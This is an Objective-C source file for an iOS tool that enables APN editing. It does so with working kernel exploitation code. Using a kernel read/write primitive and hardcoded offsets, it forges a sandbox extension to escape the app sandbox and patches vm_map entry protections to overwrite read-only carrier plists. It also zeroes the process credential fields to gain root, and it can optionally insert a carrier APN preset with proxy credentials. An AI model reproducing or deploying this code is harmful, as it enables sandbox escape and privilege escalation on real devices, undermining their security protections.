#import "apn_enable.h"
#import "krw.h"

#import <sys/mman.h>
#import <sys/stat.h>
#import <fcntl.h>
#import <unistd.h>
#import <errno.h>
#import <string.h>
#import <stdarg.h>

#pragma mark - Kernel R/W helpers

static uint64_t gAPNSlide = 0;
static uint64_t gAPNProc = 0;
static int gAPNEscaped = 0;
static int gAPNCtwapPreset = 0;

// iPhone13,1 / 24A446 kernel static addresses
static const uint64_t kAPNAllprocStatic = 0xfffffff00ad34580ULL; // allproc

// iPhone13,1 / 24A446 struct field offsets (from lara-f2 signed profile)
#define APN_OFF_PROC_PROC_RO     0x18
#define APN_OFF_PROC_RO_UCRED    0x30
#define APN_OFF_UCRED_CR_LABEL   0x78
#define APN_OFF_LABEL_SANDBOX    0x10
#define APN_OFF_SANDBOX_EXT_SET  0x10
#define APN_OFF_EXT_DATA         0x40
#define APN_OFF_EXT_DATALEN      0x48
#define APN_OFF_TASK_MAP         0x28
#define APN_OFF_PROC_TASK_OFF    0x768 // sizeof(struct proc)

static void APNLog(void (^ _Nullable logger)(NSString *), NSString *fmt, ...)
{
    va_list ap;
    va_start(ap, fmt);
    NSString *line = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    NSLog(@"[apn] %@", line);
    if (logger) logger(line);
}

// 39-bit kernel VA normalization (lara profile: va_mask 0x7fffffffff,
// sign_bit 0x4000000000, sign_extend_mask 0xffffff8000000000).
static uint64_t APNNormalize(uint64_t raw)
{
    if (!raw) return 0;
    const uint64_t mask = 0x7FFFFFFFFFULL;
    const uint64_t sign = 0x4000000000ULL;
    const uint64_t ext  = 0xFFFFFF8000000000ULL;
    uint64_t v = raw & mask;
    if (v & sign) v |= ext;
    return v;
}

static BOOL APNIsKernelPtr(uint64_t v)
{
    uint64_t c = APNNormalize(v);
    return c >= 0xFFFFFF8000000000ULL && c < 0xFFFFFFFF00000000ULL;
}

static BOOL APNRead64(uint64_t addr, uint64_t *out)
{
    uint64_t v = 0;
    for (int i = 0; i < 3; i++) {
        if (krw_kreadbuf(addr, &v, 8) == KRWStatusOK) {
            if (out) *out = v;
            return YES;
        }
        usleep(2000);
    }
    return NO;
}

static uint64_t APNRead64Raw(uint64_t addr)
{
    uint64_t v = 0;
    APNRead64(addr, &v);
    return v;
}

static uint64_t APNReadPtr(uint64_t addr)
{
    return APNNormalize(APNRead64Raw(addr));
}

static BOOL APNRead32(uint64_t addr, uint32_t *out)
{
    uint32_t v = 0;
    if (krw_kreadbuf(addr, &v, 4) != KRWStatusOK) return NO;
    if (out) *out = v;
    return YES;
}

static BOOL APNWrite64(uint64_t addr, uint64_t v)
{
    return krw_kwritebuf(addr, &v, 8) == KRWStatusOK;
}

static uint32_t APNRead32Raw(uint64_t addr)
{
    uint32_t v = 0;
    APNRead32(addr, &v);
    return v;
}

#pragma mark - Process / task lookup

static uint64_t APNFindSelfProc(pid_t pid)
{
    uint64_t allproc = kAPNAllprocStatic + gAPNSlide;
    uint64_t cur = APNReadPtr(allproc);
    for (int i = 0; i < 4096 && APNIsKernelPtr(cur); i++) {
        uint32_t p = APNRead32Raw(cur + 0x60);
        if (p == (uint32_t)pid) return cur;
        uint64_t next = APNReadPtr(cur);
        if (!APNIsKernelPtr(next) || next == cur || next == allproc) break;
        cur = next;
    }
    return 0;
}

static uint64_t APNTaskForProc(uint64_t proc)
{
    if (!APNIsKernelPtr(proc)) return 0;
    uint64_t procRo = APNReadPtr(proc + APN_OFF_PROC_PROC_RO);
    if (APNIsKernelPtr(procRo)) {
        uint64_t task = APNReadPtr(procRo + 0x8);
        if (APNIsKernelPtr(task)) return task;
    }
    return APNReadPtr(proc + APN_OFF_PROC_TASK_OFF);
}

#pragma mark - Sandbox extension escape

int apn_sandbox_escape(void (^ _Nullable logger)(NSString *line))
{
    if (gAPNEscaped) return 0;

    KRWInfo info = krw_info();
    gAPNSlide = info.kernelSlide;
    if (!gAPNSlide) {
        APNLog(logger, @"kernel slide is zero; krw_init not ready");
        return -1;
    }

    uint64_t proc = APNFindSelfProc(getpid());
    if (!APNIsKernelPtr(proc)) {
        APNLog(logger, @"self proc not found in allproc (pid=%d)", getpid());
        return -1;
    }
    gAPNProc = proc;
    APNLog(logger, @"self proc=%#llx", proc);

    uint64_t proc_ro = APNReadPtr(proc + APN_OFF_PROC_PROC_RO);
    if (!APNIsKernelPtr(proc_ro)) {
        APNLog(logger, @"proc_ro invalid %#llx", proc_ro);
        return -1;
    }
    uint64_t ucred = APNReadPtr(proc_ro + APN_OFF_PROC_RO_UCRED);
    if (!APNIsKernelPtr(ucred)) {
        APNLog(logger, @"ucred invalid %#llx", ucred);
        return -1;
    }
    uint64_t label = APNReadPtr(ucred + APN_OFF_UCRED_CR_LABEL);
    uint64_t sandbox = APNIsKernelPtr(label) ?
        APNReadPtr(label + APN_OFF_LABEL_SANDBOX) : 0;
    uint64_t ext_set = APNIsKernelPtr(sandbox) ?
        APNReadPtr(sandbox + APN_OFF_SANDBOX_EXT_SET) : 0;
    APNLog(logger, @"proc_ro=%#llx ucred=%#llx label=%#llx sandbox=%#llx ext_set=%#llx",
           proc_ro, ucred, label, sandbox, ext_set);
    if (!APNIsKernelPtr(ext_set)) {
        APNLog(logger, @"ext_set invalid");
        return -1;
    }

    // Option B: take one class node from bucket 4 (read class) with a long
    // enough extension path buffer, restore it to read-write class and move it
    // into bucket 0, then point its path at "/".
    uint64_t prev = 0;
    uint64_t hdr = APNNormalize(APNRead64Raw(ext_set + 4 * 8));
    int guard = 0;
    while (APNIsKernelPtr(hdr) && guard++ < 64) {
        uint64_t ext = APNReadPtr(hdr + 0x08);
        if (APNIsKernelPtr(ext)) {
            uint64_t data = APNRead64Raw(ext + APN_OFF_EXT_DATA);
            uint64_t dl = APNRead64Raw(ext + APN_OFF_EXT_DATALEN);
            if (APNIsKernelPtr(data) && dl >= 0x41) break;
        }
        prev = hdr;
        hdr = APNReadPtr(hdr + 0x00);
    }
    if (!APNIsKernelPtr(hdr)) {
        APNLog(logger, @"no suitable class node in bucket 4");
        return -1;
    }

    uint64_t ext_raw = 0, data = 0, dl = 0;
    if (!APNRead64(hdr + 0x08, &ext_raw)) return -1;
    uint64_t ext = APNNormalize(ext_raw);
    if (!APNIsKernelPtr(ext)) return -1;
    if (!APNRead64(ext + APN_OFF_EXT_DATA, &data) || !APNIsKernelPtr(data)) {
        APNLog(logger, @"chosen ext data invalid %#llx", data);
        return -1;
    }
    if (!APNRead64(ext + APN_OFF_EXT_DATALEN, &dl) || dl < 0x41) {
        APNLog(logger, @"chosen ext len invalid %#llx (need >= 0x41)", dl);
        return -1;
    }
    uint64_t classPtr = data + 0x20;
    if (!APNIsKernelPtr(classPtr)) return -1;

    uint64_t oldClassPtr = APNRead64Raw(hdr + 0x10);
    if (!APNIsKernelPtr(oldClassPtr)) {
        APNLog(logger, @"old class ptr invalid %#llx", oldClassPtr);
        return -1;
    }
    APNLog(logger, @"chosen hdr=%#llx ext=%#llx data=%#llx len=%#llx oldClass=%#llx",
           hdr, ext, data, dl, oldClassPtr);

    const char *rw = "com.apple.app-sandbox.read-write";
    uint8_t cls[33];
    memset(cls, 0, sizeof(cls));
    memcpy(cls, rw, strlen(rw));
    for (int q = 0; q < 4; q++) {
        uint64_t v = 0;
        memcpy(&v, cls + q * 8, 8);
        if (!APNWrite64(classPtr + (uint64_t)q * 8, v)) {
            APNLog(logger, @"class string write failed q=%d", q);
            return -1;
        }
    }
    uint64_t tail = APNRead64Raw(classPtr + 32);
    tail &= ~0xFFULL;
    if (!APNWrite64(classPtr + 32, tail)) {
        APNLog(logger, @"class tail write failed");
        return -1;
    }

    if (!APNWrite64(hdr + 0x10, classPtr)) {
        APNLog(logger, @"hdr class ptr write failed; restoring");
        APNWrite64(hdr + 0x10, oldClassPtr);
        return -1;
    }
    if (APNRead64Raw(hdr + 0x10) != classPtr) {
        APNLog(logger, @"hdr class ptr verify failed; restoring");
        APNWrite64(hdr + 0x10, oldClassPtr);
        return -1;
    }

    uint64_t next = APNReadPtr(hdr + 0x00);
    if (prev) {
        if (!APNWrite64(prev + 0x00, next)) {
            APNLog(logger, @"bucket unlink write failed");
            return -1;
        }
    } else {
        if (!APNWrite64(ext_set + 4 * 8, next)) {
            APNLog(logger, @"bucket head write failed");
            return -1;
        }
    }
    uint64_t newhead = APNReadPtr(ext_set + 0 * 8);
    if (!APNWrite64(hdr + 0x00, newhead)) return -1;
    if (!APNWrite64(ext_set + 0 * 8, hdr)) return -1;

    uint8_t pbuf[8] = {'/', 0, 0, 0, 0, 0, 0, 0};
    if (krw_kwritebuf(data, pbuf, 8) != KRWStatusOK) return -1;
    if (!APNWrite64(ext + APN_OFF_EXT_DATALEN, 1)) return -1;

    // Verify with a real filesystem write outside the app container.
    NSString *probe = [NSString stringWithFormat:@"/var/mobile/.apn_probe_%d", getpid()];
    int fd = open(probe.fileSystemRepresentation,
                  O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (fd < 0) {
        APNLog(logger, @"sandbox escape verify open failed errno=%d (%s)",
               errno, strerror(errno));
        return -1;
    }
    close(fd);
    unlink(probe.fileSystemRepresentation);
    gAPNEscaped = 1;
    APNLog(logger, @"sandbox escape ready (file write outside container verified)");
    return 0;
}

#pragma mark - Carrier plist patching

// The carrier plist directory is write-denied by the sandbox, but the file is
// readable. Write through a MAP_SHARED mapping whose vm_map_entry prot is
// raised to RW via kernel R/W (the same trick lara-f2's VFS overwrite uses).
static BOOL APNPatchEntryProt(uint64_t entry)
{
    uint32_t flags = 0;
    if (!APNRead32(entry + 0x38, &flags)) return NO;
    uint32_t nf = flags;
    nf = (nf & ~0x70u) | (3u << 4);
    nf = (nf & ~0xF00u) | (3u << 8);
    if (nf == flags) return YES;
    return krw_kwritebuf(entry + 0x38, &nf, 4) == KRWStatusOK;
}

static uint64_t APNFindMapEntry(uint64_t vmMap, uint64_t uaddr)
{
    for (int k = 0; k < 2; k++) {
        uint64_t entry = APNReadPtr(vmMap + (uint64_t)k * 8);
        for (int i = 0; i < 20000 && APNIsKernelPtr(entry); i++) {
            uint64_t start = APNRead64Raw(entry + 0x10);
            uint64_t end = APNRead64Raw(entry + 0x18);
            if (uaddr >= start && uaddr < end) return entry;
            uint64_t next = APNReadPtr(entry + 0x8);
            if (!APNIsKernelPtr(next) || next == entry) break;
            entry = next;
        }
    }
    return 0;
}

static BOOL APNMapWriteFile(NSString *path, NSData *out,
                            void (^ _Nullable logger)(NSString *))
{
    int fd = open(path.fileSystemRepresentation, O_RDONLY);
    if (fd < 0) {
        APNLog(logger, @"map write: open read failed errno=%d", errno);
        return NO;
    }
    struct stat st;
    if (fstat(fd, &st) != 0 || st.st_size < 0) { close(fd); return NO; }
    size_t size = (size_t)st.st_size;
    if (out.length != size) {
        APNLog(logger, @"map write: plist length (%lu) != file size (%zu)",
               (unsigned long)out.length, size);
        close(fd);
        return NO;
    }
    void *map = mmap(NULL, size ? size : 1, PROT_READ, MAP_SHARED, fd, 0);
    if (map == MAP_FAILED) {
        APNLog(logger, @"map write: mmap failed errno=%d", errno);
        close(fd);
        return NO;
    }
    uint64_t task = APNTaskForProc(gAPNProc);
    uint64_t vmMap = task ? APNReadPtr(task + APN_OFF_TASK_MAP) : 0;
    uint64_t entry = APNIsKernelPtr(vmMap) ?
        APNFindMapEntry(vmMap, (uint64_t)map) : 0;
    BOOL ok = entry && APNPatchEntryProt(entry);
    if (ok) {
        memcpy(map, out.bytes, out.length);
    } else {
        APNLog(logger, @"map write: vm_map entry not found (vmMap=%#llx map=%p entry=%#llx)",
               vmMap, map, entry);
    }
    munmap(map, size);
    close(fd);
    return ok;
}

// Pad a binary plist to an exact file size WITHOUT leaving garbage before the
// trailer (CoreFoundation requires the trailer to sit exactly after the offset
// table). We add one unreferenced dummy ASCII-string object before the offset
// table, append its offset-table entry, and update the trailer
// (numObjects + 1, offsetTableOffset + objSize).
static uint64_t APNReadBE(const uint8_t *p, size_t n)
{
    uint64_t v = 0;
    for (size_t i = 0; i < n; i++) v = (v << 8) | p[i];
    return v;
}

static void APNWriteBE(uint8_t *p, uint64_t v, size_t n)
{
    for (size_t i = 0; i < n; i++) p[n - 1 - i] = (uint8_t)(v >> (8 * i));
}

static NSData *APNPadBinaryPlist(NSData *in, NSUInteger target)
{
    if (!in || in.length < 40 || in.length > target) return nil;
    if (in.length == target) return in;
    const uint8_t *b = in.bytes;
    const uint8_t *tr = b + in.length - 32;
    uint8_t offIntSize = tr[6], objRefSize = tr[7];
    if (offIntSize < 1 || offIntSize > 8 || objRefSize < 1 || objRefSize > 8)
        return nil;
    uint64_t numObjects = APNReadBE(tr + 8, 8);
    uint64_t offTableOff = APNReadBE(tr + 24, 8);
    if (offTableOff + numObjects * offIntSize + 32 != in.length) return nil;
    NSUInteger delta = target - in.length;
    if (delta < (NSUInteger)offIntSize + 1) return nil;
    NSUInteger objSize = delta - offIntSize;
    if (offIntSize < 8 &&
        (offTableOff + objSize) >= (1ULL << (8 * offIntSize))) return nil;

    NSMutableData *dummy = [NSMutableData dataWithLength:objSize];
    uint8_t *db = dummy.mutableBytes;
    BOOL built = NO;
    if (objSize <= 15) {
        db[0] = (uint8_t)(0x50 | (objSize - 1));
        memset(db + 1, 'A', objSize - 1);
        built = YES;
    } else {
        static const int ks[4] = {1, 2, 4, 8};
        static const int marks[4] = {0, 1, 2, 3};
        for (int i = 0; i < 4 && !built; i++) {
            int k = ks[i];
            if (objSize < (NSUInteger)(2 + k)) continue;
            NSUInteger cnt = objSize - 2 - k;
            if (k < 8 && cnt >= (1ULL << (8 * k))) continue;
            db[0] = 0x5F;
            db[1] = (uint8_t)(0x10 | marks[i]);
            APNWriteBE(db + 2, cnt, k);
            memset(db + 2 + k, 'A', cnt);
            built = YES;
        }
    }
    if (!built) return nil;

    NSMutableData *out = [NSMutableData dataWithLength:target];
    if (!out) return nil;
    uint8_t *o = out.mutableBytes;
    memcpy(o, b, offTableOff);
    memcpy(o + offTableOff, db, objSize);
    memcpy(o + offTableOff + objSize, b + offTableOff,
           numObjects * offIntSize);
    APNWriteBE(o + offTableOff + objSize + numObjects * offIntSize,
               offTableOff, offIntSize);
    memcpy(o + target - 32, tr, 32);
    APNWriteBE(o + target - 32 + 8, numObjects + 1, 8);
    APNWriteBE(o + target - 32 + 24, offTableOff + objSize, 8);
    return out;
}

static void APNApplyCtwapPreset(NSMutableDictionary *dict,
                                  void (^ _Nullable logger)(NSString *),
                                  NSString *name)
{
    id apns = dict[@"apns"];
    if (![apns isKindOfClass:NSArray.class]) return;
    int changed = 0;
    for (id item in (NSArray *)apns) {
        if (![item isKindOfClass:NSDictionary.class]) continue;
        NSArray *configs = item[@"configuration"];
        if ([configs isKindOfClass:NSArray.class]) {
            for (id conf in configs) {
                if (![conf isKindOfClass:NSMutableDictionary.class]) continue;
                NSMutableDictionary *m = conf;
                NSNumber *tm = m[@"type-mask"];
                if ([tm isKindOfClass:NSNumber.class] &&
                    (tm.unsignedLongLongValue & 1) == 0) continue;
                m[@"apn"] = @"ctwap";
                m[@"username"] = @"ctwap@mycdma.cn";
                m[@"password"] = @"vnet.mobi";
                m[@"Proxy"] = @"10.0.0.200:80";
                m[@"ProxyServer"] = @"10.0.0.200";
                m[@"ProxyPort"] = @80;
                changed++;
            }
        } else if ([item isKindOfClass:NSMutableDictionary.class]) {
            NSMutableDictionary *m = (NSMutableDictionary *)item;
            NSNumber *tm = m[@"type-mask"];
            if (![tm isKindOfClass:NSNumber.class] ||
                (tm.unsignedLongLongValue & 1) != 0) {
                m[@"apn"] = @"ctwap";
                m[@"username"] = @"ctwap@mycdma.cn";
                m[@"password"] = @"vnet.mobi";
                m[@"Proxy"] = @"10.0.0.200:80";
                m[@"ProxyServer"] = @"10.0.0.200";
                m[@"ProxyPort"] = @80;
                changed++;
            }
        }
    }
    if (changed) {
        APNLog(logger, @"%@: ctwap preset applied to %d APN entries",
               name, changed);
    }
}

static BOOL APNPatchPlistFile(NSString *path, void (^ _Nullable logger)(NSString *))
{
    NSFileManager *fm = NSFileManager.defaultManager;
    if (![fm fileExistsAtPath:path]) return NO;
    struct stat st;
    if (stat(path.fileSystemRepresentation, &st) != 0 || st.st_size <= 0) {
        APNLog(logger, @"stat failed: %@", path.lastPathComponent);
        return NO;
    }
    NSUInteger targetSize = (NSUInteger)st.st_size;

    NSError *err = nil;
    NSData *data = [NSData dataWithContentsOfFile:path options:0 error:&err];
    if (!data) {
        APNLog(logger, @"read failed %@: %@", path, err.localizedDescription ?: @"?");
        return NO;
    }
    @try {
        NSPropertyListFormat origFmt = 0;
        id obj = [NSPropertyListSerialization propertyListWithData:data
            options:NSPropertyListMutableContainersAndLeaves
            format:&origFmt error:&err];
        if (![obj isKindOfClass:NSDictionary.class]) {
            // A previous attempt may have written an invalid plist. Rebuild
            // from the original copy saved in Documents before any edit.
            NSString *docsDir = [NSSearchPathForDirectoriesInDomains(
                NSDocumentDirectory, NSUserDomainMask, YES) firstObject];
            NSString *origPath = docsDir ? [docsDir stringByAppendingPathComponent:
                [@"orig_" stringByAppendingString:path.lastPathComponent]] : nil;
            NSData *origData = origPath ? [NSData dataWithContentsOfFile:origPath] : nil;
            NSPropertyListFormat origFmt2 = 0;
            id origObj = origData ? [NSPropertyListSerialization
                propertyListWithData:origData
                options:NSPropertyListMutableContainersAndLeaves
                format:&origFmt2 error:NULL] : nil;
            if (![origObj isKindOfClass:NSDictionary.class]) {
                APNLog(logger, @"not a plist dictionary and no backup: %@",
                       path.lastPathComponent);
                return NO;
            }
            APNLog(logger, @"%@: current plist invalid, using backup orig",
                   path.lastPathComponent);
            data = origData;
            obj = origObj;
            origFmt = origFmt2;
        }
        // Save the untouched original once, for future repair.
        static NSMutableSet<NSString *> *savedNames;
        if (!savedNames) savedNames = [NSMutableSet set];
        NSString *docs = [NSSearchPathForDirectoriesInDomains(
            NSDocumentDirectory, NSUserDomainMask, YES) firstObject];
        if (docs.length && ![savedNames containsObject:path.lastPathComponent]) {
            NSString *origPath = [docs stringByAppendingPathComponent:
                [@"orig_" stringByAppendingString:path.lastPathComponent]];
            if (![fm fileExistsAtPath:origPath]) {
                [data writeToFile:origPath atomically:NO];
                [savedNames addObject:path.lastPathComponent];
            }
        }

        NSMutableDictionary *dict = [obj isKindOfClass:NSMutableDictionary.class]
            ? obj : [obj mutableCopy];
        id oldEdge = dict[@"AllowEDGEEditing"];
        id oldAttach = dict[@"AllowAttachAPNEditing"];
        dict[@"AllowEDGEEditing"] = @YES;
        dict[@"AllowAttachAPNEditing"] = @YES;
        [dict removeObjectForKey:@"MyAccountURLTitle"];
        [dict removeObjectForKey:@"MyAccountURL"];
        [dict removeObjectForKey:@"CarrierBookmarks"];
        if (gAPNCtwapPreset) APNApplyCtwapPreset(dict, logger, path.lastPathComponent);

        NSData *out = [NSPropertyListSerialization dataWithPropertyList:dict
            format:NSPropertyListBinaryFormat_v1_0 options:0 error:&err];
        if (!out) {
            APNLog(logger, @"serialize failed %@", path.lastPathComponent);
            return NO;
        }
        if (out.length > targetSize) {
            NSArray<NSString *> *optional = @[
                @"RemoteCardProvisioningSettings",
                @"PhoneNumberRegistrationGatewayAddress",
                @"StatusBarImages",
                @"StockSymboli",
                @"CustomerServicePhoneNumber",
                @"OTASoftwareUpdate",
                @"CarrierBookmarks",
                @"RoamingVoicemailPilotNumber",
                @"CellularDataUsage",
                @"ShowDialAssist",
                @"VisualVoicemailServiceName",
                @"SMSSettings",
                @"MMS",
                @"PushSettings",
                @"VoicemailPilotNumber",
                @"DerPriFileName",
                @"CarrierEntitlements",
            ];
            NSMutableArray<NSString *> *removed = [NSMutableArray array];
            for (NSString *key in optional) {
                if (out.length <= targetSize) break;
                if (dict[key] == nil) continue;
                [dict removeObjectForKey:key];
                [removed addObject:key];
                NSData *again = [NSPropertyListSerialization
                    dataWithPropertyList:dict
                    format:NSPropertyListBinaryFormat_v1_0
                    options:0 error:&err];
                if (!again) break;
                out = again;
            }
            APNLog(logger, @"%@: trimmed %@ -> %lu/%lu",
                   path.lastPathComponent, removed,
                   (unsigned long)out.length, (unsigned long)targetSize);
        }
        NSData *padded = APNPadBinaryPlist(out, targetSize);
        if (!padded) {
            APNLog(logger, @"@%@: cannot grow plist %lu to file size %lu",
                   path.lastPathComponent, (unsigned long)out.length,
                   (unsigned long)targetSize);
            return NO;
        }
        if (!APNMapWriteFile(path, padded, logger)) {
            APNLog(logger, @"@%@: map write failed", path.lastPathComponent);
            return NO;
        }

        NSData *back = [NSData dataWithContentsOfFile:path];
        NSPropertyListFormat backFmt = 0;
        id verify = back ? [NSPropertyListSerialization propertyListWithData:back
            options:0 format:&backFmt error:NULL] : nil;
        BOOL ok = [verify isKindOfClass:NSDictionary.class] &&
            [verify[@"AllowEDGEEditing"] boolValue] &&
            [verify[@"AllowAttachAPNEditing"] boolValue] &&
            verify[@"MyAccountURLTitle"] == nil;
        APNLog(logger, @"patched %@: EDGE %@->1 attach %@->1 verify=%d",
               path.lastPathComponent, oldEdge, oldAttach, ok);
        return ok;
    } @catch (NSException *ex) {
        APNLog(logger, @"exception on %@: %@", path.lastPathComponent, ex.description);
        return NO;
    }
}

void apn_set_ctwap_preset(BOOL enabled)
{
    gAPNCtwapPreset = enabled ? 1 : 0;
}

int apn_prepare_reboot(void (^ _Nullable logger)(NSString *line))
{
    if (!APNIsKernelPtr(gAPNProc)) {
        APNLog(logger, @"prepare reboot: no self proc");
        return -1;
    }
    uint64_t procRo = APNReadPtr(gAPNProc + APN_OFF_PROC_PROC_RO);
    uint64_t ucred = APNIsKernelPtr(procRo) ?
        APNReadPtr(procRo + APN_OFF_PROC_RO_UCRED) : 0;
    if (!APNIsKernelPtr(ucred)) {
        APNLog(logger, @"prepare reboot: ucred invalid");
        return -1;
    }
    uint32_t before[8] = {0};
    if (krw_kreadbuf(ucred, before, sizeof(before)) != KRWStatusOK) {
        APNLog(logger, @"prepare reboot: ucred read failed");
        return -1;
    }
    APNLog(logger, @"ucred %#llx: ref=%u uid=%u gid=%u ruid=%u rgid=%u svuid=%u svgid=%u ngroups=%u",
           ucred, before[0], before[1], before[2], before[3], before[4],
           before[5], before[6], before[7]);
    // struct ucred: cr_ref(0x0, u32), cr_uid(0x4), cr_gid(0x8), cr_ruid(0xc),
    // cr_rgid(0x10), cr_svuid(0x14), cr_svgid(0x18), cr_ngroups(0x1c).
    for (int off = 4; off <= 0x18; off += 4) {
        uint32_t zero = 0;
        if (krw_kwritebuf(ucred + (uint64_t)off, &zero, 4) != KRWStatusOK) {
            APNLog(logger, @"prepare reboot: uid write failed at %d", off);
            return -1;
        }
    }
    uint32_t after[8] = {0};
    krw_kreadbuf(ucred, after, sizeof(after));
    APNLog(logger, @"prepare reboot: uid now=%u gid=%u ruid=%u rgid=%u svuid=%u svgid=%u",
           after[1], after[2], after[3], after[4], after[5], after[6]);
    return 0;
}

int apn_enable_run(void (^ _Nullable logger)(NSString *line))
{
    APNLog(logger, @"APN enabler start (pid=%d)", getpid());
    if (apn_sandbox_escape(logger) != 0) {
        APNLog(logger, @"sandbox escape failed");
        return -1;
    }

    NSArray<NSString *> *paths = @[
        @"/var/mobile/Library/Carrier Bundles/Library/Preferences/com.apple.carrier_1.plist",
        @"/var/mobile/Library/Carrier Bundles/Library/Preferences/com.apple.carrier_2.plist",
        @"/var/mobile/Library/Carrier Bundles/Library/Preferences/com.apple.carrier.plist",
        @"/var/mobile/Library/Carrier Bundles/Library/Preferences/com.apple.carrier.default.plist",
        @"/var/mobile/Library/Preferences/com.apple.carrier_1.plist",
        @"/var/mobile/Library/Preferences/com.apple.carrier_2.plist",
        @"/var/mobile/Library/Preferences/com.apple.carrier.plist",
    ];

    // On iOS 27 the persistent carrier configuration lives in
    // /var/mobile/Library/Carrier Bundles/Overlay/device+carrier+<MCCMNC>+<...>.plist.
    // Patch every overlay plist too, otherwise the change disappears after a
    // reboot (CommCenter regenerates the preferences copy from the overlay).
    NSMutableArray<NSString *> *all = [paths mutableCopy];
    NSString *overlay = @"/var/mobile/Library/Carrier Bundles/Overlay";
    NSArray<NSString *> *files = [[NSFileManager defaultManager]
        contentsOfDirectoryAtPath:overlay error:NULL];
    for (NSString *name in files) {
        if ([name.pathExtension isEqualToString:@"plist"]) {
            [all addObject:[overlay stringByAppendingPathComponent:name]];
        }
    }

    int patched = 0;
    for (NSString *path in all) {
        if (APNPatchPlistFile(path, logger)) patched++;
    }
    APNLog(logger, @"APN enabler done: patched=%d", patched);
    return patched > 0 ? 0 : -1;
}
